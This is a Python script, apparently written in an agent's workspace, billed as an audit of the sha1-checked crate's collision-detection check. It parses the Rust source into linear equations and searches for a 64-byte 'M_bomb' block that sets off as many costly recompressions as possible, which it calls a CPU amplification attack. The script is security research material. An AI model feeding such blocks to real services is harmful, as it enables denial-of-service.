#!/usr/bin/env python3
"""White-box cryptanalytic audit of real SHA1DC (sha1-checked-0.10.0 / Marc Stevens sha1collisiondetection):
1. Extracts EVERY exact GF(2) linear equation of ubc_check() over 512-bit W[0..15].
2. Computes the EXACT maximum subset of the 32 DVs simultaneously triggerable by ONE 64-byte block M_bomb
   (forcing worst-case N-way full 80-step recompression on every block — a p99 CPU amplification attack!).
3. Outputs M_bomb for live verification & nanosecond benchmarking directly against real sha1-checked-0.10.0!"""
import re

src = open("/home/agent/.cargo/registry/src/index.crates.io-1949cf8c6b5b557f/sha1-checked-0.10.0/src/ubc_check.rs").read()
dv_bits = {m.group(1): int(m.group(2)) for m in re.finditer(r'const (DV_\w+_BIT):\s*u32\s*=\s*1 << (\d+);', src)}
body = src[src.index("pub const fn ubc_check"):]

sched = [[0]*32 for _ in range(80)]
for i in range(16):
    for b in range(32): sched[i][b] = 1 << (32*i + b)
for t in range(16, 80):
    for b in range(32):
        sb = (b - 1) & 31
        sched[t][b] = sched[t-3][sb] ^ sched[t-8][sb] ^ sched[t-14][sb] ^ sched[t-16][sb]

def eval_expr_bit(expr, target_bit):
    expr = expr.strip()
    m = re.match(r'^\(([^()]+)\)\s*(>>|<<)\s*(\d+)$', expr)
    if m:
        inner, op, sh = m.group(1), m.group(2), int(m.group(3))
        nb = target_bit + sh if op == ">>" else target_bit - sh
        return eval_expr_bit(inner, nb) if (0 <= nb < 32) else 0
    if expr.startswith("(") and expr.endswith(")"):
        return eval_expr_bit(expr[1:-1], target_bit)
    mask = 0
    for term in expr.split("^"):
        term = term.strip()
        m2 = re.match(r'^w\[(\d+)\]\s*(?:(>>|<<)\s*(\d+))?$', term)
        assert m2, f"Unparsed: {term!r}"
        wi = int(m2.group(1))
        nb = (target_bit + int(m2.group(3)) if m2.group(2) == ">>" else target_bit - int(m2.group(3))) if m2.group(2) else target_bit
        if 0 <= nb < 32: mask ^= sched[wi][nb]
    return mask

per_dv_eqs = {i: [] for i in range(32)}
clean = re.sub(r'\s+', ' ', re.sub(r'//.*', '', body))
pat_if_and = re.compile(r'if mask & (DV_\w+_BIT) != 0 && \((.*?)\) \{ mask &= !\1;?\s*\}')
spans = []
for m in pat_if_and.finditer(clean):
    spans.append(m.span())
    dv = dv_bits[m.group(1)]
    for c in m.group(2).split("||"):
        c = c.strip()
        mc = re.match(r'^\((.+)\)\s*&\s*\(1 << (\d+)\)\s*(!=|==)\s*0$', c) or re.match(r'^(.+?)\s*&\s*\(1 << (\d+)\)\s*(!=|==)\s*0$', c)
        per_dv_eqs[dv].append((eval_expr_bit(mc.group(1), int(mc.group(2))), 0 if mc.group(3) == "!=" else 1))

rem = clean
for a, b in reversed(spans): rem = rem[:a] + " " + rem[b:]

pat_andeq = re.compile(r'mask &= ([^;{}]+?)\s*\|\s*!(\(?DV_[^;{}]+?\)?)\s*[;{}]')
for m in pat_andeq.finditer(rem):
    lhs, rhs_dvs = m.group(1).strip(), m.group(2).strip()
    dvs = [dv_bits[name] for name in re.findall(r'DV_\w+_BIT', rhs_dvs)]
    m1 = re.match(r'^\((.+)\s*&\s*1\)\.wrapping_sub\(1\)$', lhs)
    m2 = re.match(r'^\((.+)\s*&\s*\(1 << (\d+)\)\)\.wrapping_sub\(\(?1\)? << \2\)$', lhs)
    m3 = re.match(r'^\(0u32\)\.wrapping_sub\((.+)\s*&\s*1\)$', lhs)
    m4 = re.match(r'^\(0u32\)\.wrapping_sub\((.+)\s*&\s*\(1 << (\d+)\)\)$', lhs)
    m5 = re.match(r'^(!?)\((.+?)\)\s*(<<|>>)\s*(\d+)$', lhs)
    m6 = re.match(r'^!(\(.+\))$', lhs)
    if m1:
        msk = eval_expr_bit(m1.group(1), 0)
        for dv in dvs: per_dv_eqs[dv].append((msk, 0))
    elif m2:
        msk = eval_expr_bit(m2.group(1), int(m2.group(2)))
        for dv in dvs: per_dv_eqs[dv].append((msk, 0))
    elif m3:
        msk = eval_expr_bit(m3.group(1), 0)
        for dv in dvs: per_dv_eqs[dv].append((msk, 1))
    elif m4:
        msk = eval_expr_bit(m4.group(1), int(m4.group(2)))
        for dv in dvs: per_dv_eqs[dv].append((msk, 1))
    elif m5 and len(dvs) == 1:
        dv = dvs[0]; inv = (m5.group(1) == "!"); op = m5.group(3); sh = int(m5.group(4))
        src_bit = (dv - sh) if op == "<<" else (dv + sh)
        per_dv_eqs[dv].append((eval_expr_bit(m5.group(2), src_bit), 0 if inv else 1))
    elif m6 and len(dvs) == 1:
        dv = dvs[0]
        per_dv_eqs[dv].append((eval_expr_bit(m6.group(1), dv), 0))
    else:
        raise ValueError(f"Unparsed: {lhs} | {rhs_dvs}")

def check_subset(dv_list):
    pivs = {}
    for dv in dv_list:
        for m, r in per_dv_eqs[dv]:
            while m:
                b = m.bit_length()-1
                if b in pivs: pm, pr = pivs[b]; m ^= pm; r ^= pr
                else: pivs[b] = (m, r); break
            else:
                if r: return None, 0
    sol = 0
    for b in sorted(pivs.keys()):
        pm, pr = pivs[b]
        if pr ^ (bin((pm ^ (1<<b)) & sol).count('1') & 1): sol |= (1 << b)
    return sol, len(pivs)

adj = {i: set() for i in range(32)}
for i in range(32):
    assert check_subset([i])[0] is not None
    for j in range(i+1, 32):
        if check_subset([i, j])[0] is not None:
            adj[i].add(j); adj[j].add(i)

sol_all, rk_all = check_subset(list(range(32)))
print(f"All 32 DVs simultaneously consistent? {sol_all is not None} (rank={rk_all})")
best_set = []
if sol_all is None:
    order = sorted(range(32), key=lambda x: -len(adj[x]))
    def search(chosen, cands, pivs):
        global best_set
        if len(chosen) + len(cands) <= len(best_set): return
        if len(chosen) > len(best_set): best_set = chosen[:]
        for idx, dv in enumerate(cands):
            if len(chosen) + (len(cands) - idx) <= len(best_set): break
            npivs = dict(pivs); ok = True
            for m, r in per_dv_eqs[dv]:
                while m:
                    b = m.bit_length()-1
                    if b in npivs: pm, pr = npivs[b]; m ^= pm; r ^= pr
                    else: npivs[b] = (m, r); break
                else:
                    if r: ok = False; break
            if ok:
                ncands = [x for x in cands[idx+1:] if x in adj[dv]]
                search(chosen + [dv], ncands, npivs)
    search([], order, {})
    sol, rk = check_subset(best_set)
    print(f"EXACT MAXIMUM SIMULTANEOUSLY TRIGGERABLE DVs ON ONE 64-BYTE BLOCK: {len(best_set)} / 32 DVs (rank={rk}/512 => 2^{512-rk} bomb blocks!)")
    print(f"  Triggered DV indices: {sorted(best_set)}")
else:
    best_set = list(range(32)); sol = sol_all; rk = rk_all

W16 = [(sol >> (32*i)) & 0xFFFFFFFF for i in range(16)]
print("  M_bomb W[0..15]:", [f"0x{x:08x}" for x in W16])
print("  M_bomb (64B hex):", "".join(f"{x:08x}" for x in W16))
